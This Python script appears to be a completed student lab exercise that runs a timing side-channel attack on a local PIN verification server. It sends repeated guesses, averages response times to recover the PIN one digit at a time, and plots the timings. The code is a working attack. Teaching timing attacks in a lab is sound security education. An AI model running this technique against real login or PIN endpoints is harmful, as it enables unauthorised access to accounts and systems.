import sys
import time
import requests
import os

import matplotlib
matplotlib.use("Agg")
import matplotlib.pyplot as plt

# Target configuration
URL = "http://127.0.0.1:5000/verify"
STUDENT_ID = "047"  # TODO: Put your student id (last 3 digits)
HEADERS = {"X-Student-ID": STUDENT_ID, "Content-Type": "application/json"}

# Attack configuration parameters
PIN_LENGTH = 4
SAMPLES_PER_GUESS = 5  # Number of samples per digit to average out noise
DIGITS = "0123456789"

# folder to keep the bar charts (made automaticlly if not present)
PLOTS_DIR = "Plots"


def measure_response_time(candidate_pin: str) -> float:
  """Sends a request to the target server and returns the elapsed time in milliseconds."""
  start_time = time.perf_counter()
  try:
    response = requests.post(
        URL, json={"pin": candidate_pin}, headers=HEADERS, timeout=5
    )
    elapsed_ms = (time.perf_counter() - start_time) * 1000
    return elapsed_ms, response.status_code
  except requests.RequestException as e:
    print(f"\n[!] Error connecting to target server: {e}")
    sys.exit(1)


def get_average_timing(candidate_pin: str, samples: int) -> tuple[float, bool]:
  """Averages response times across multiple samples to smooth out system noise."""

  # TODO: Request sample number of times and return average elapsed time and whether the request was a success

  # send the same guess a few times and add up the times, then divide to get the average.
  # if any of the tries comes back with 200 OK it means the pin was fully correct.
  total_time = 0.0
  success = False
  for i in range(samples):
    elapsed_ms, status_code = measure_response_time(candidate_pin)
    total_time += elapsed_ms
    if status_code == 200:
      success = True
  avg_time = total_time / samples

  return avg_time, success


def save_bar_chart(position: int, timings: list, known_prefix: str):
  """Saves a horizontal bar chart of the average time for every digit at one position."""

  labels = []
  for d in DIGITS:
    labels.append((known_prefix + d).ljust(PIN_LENGTH, "0"))

  plt.figure(figsize=(8, 5))
  plt.barh(labels, timings, color="cornflowerblue")
  plt.xlabel("Average response time (ms)")
  plt.ylabel("Candidate PIN")
  plt.title(f"Timing per digit at PIN position {position + 1}")
  plt.gca().invert_yaxis()  # put 0.. on top so it reads top-to-bottom like the sample
  plt.tight_layout()

  out_path = os.path.join(PLOTS_DIR, f"position_{position + 1}.png")
  plt.savefig(out_path, dpi=120)
  plt.close()
  print(f"    [saved chart] {out_path}")


def recover_secret_pin():
  print("=" * 60)
  print(f" Starting Timing Attack Exploit against {URL}")
  print(f" Target Student ID : {STUDENT_ID}")
  print(f" Samples per guess : {SAMPLES_PER_GUESS}")
  print("=" * 60 + "\n")

  # make sure the Plots folder exists before we try to save anything
  if not os.path.exists(PLOTS_DIR):
    os.makedirs(PLOTS_DIR)

  known_prefix = ""

  # TODO: Use the methods to build up the secret pin

  # go one position at a time. for each position i try all 10 digits, measure the
  # average time, and the digit that takes the LONGEST is the correct one (because the
  # server keeps comparing further when the prefix is right).
  for position in range(PIN_LENGTH):
    print(f"[*] Recovering digit at position {position + 1} of {PIN_LENGTH} ...")

    timings = []          # avg time for each digit, needed for the chart
    success_digit = None  # if some guess returns 200 OK we remember it here

    for digit in DIGITS:
      # keep the guess full length by padding the rest with zeros
      candidate = (known_prefix + digit).ljust(PIN_LENGTH, "0")

      avg_time, is_success = get_average_timing(candidate, SAMPLES_PER_GUESS)
      timings.append(avg_time)
      print(f"    tried {candidate} -> {avg_time:7.3f} ms")

      if is_success:
        success_digit = digit

    # save the bar chart for this position (all 10 digits, for Task 3)
    save_bar_chart(position, timings, known_prefix)

    # the winning digit is the one with the biggest average time
    best_index = timings.index(max(timings))
    best_digit = DIGITS[best_index]

    # but if a guess actually returned 200 OK, that is 100% the right digit
    if success_digit is not None:
      best_digit = success_digit

    known_prefix = known_prefix + best_digit
    print(f"[+] Found digit '{best_digit}' -> pin so far: {known_prefix}\n")

    # Automatically terminate upon receiving an HTTP 200 OK status code
    if success_digit is not None:
      print("[+] Server replied 200 OK, the whole PIN is correct. Stopping the search early.\n")
      break

  # completenesss
  # if we stopped early on an HTTP 200 (executd BREAK before testing pos4 of the outer loop), the positions we never reached are all zeros
  # (that trailing-zero padding is exactly what made the early guess match), so pad the
  # recovered prefix back up to the full 4 digits before reporting it.
  if len(known_prefix) < PIN_LENGTH:
    known_prefix = known_prefix.ljust(PIN_LENGTH, "0")
    print(f"[*] Padded recovered PIN with trailing zeros -> {known_prefix}\n")

  # Final verification check
  print("[*] Verifying recovered PIN with server...")
  avg_time, is_success = get_average_timing(known_prefix, samples=1)
  if is_success:
    print("\n" + "=" * 60)
    print(f"[+] VERIFIED! Recovered PIN: {known_prefix}")
    print("=" * 60)
  else:
    print("\n[-] Failed to verify recovered PIN. Consider increasing SAMPLES_PER_GUESS.")


if __name__ == "__main__":
  recover_secret_pin()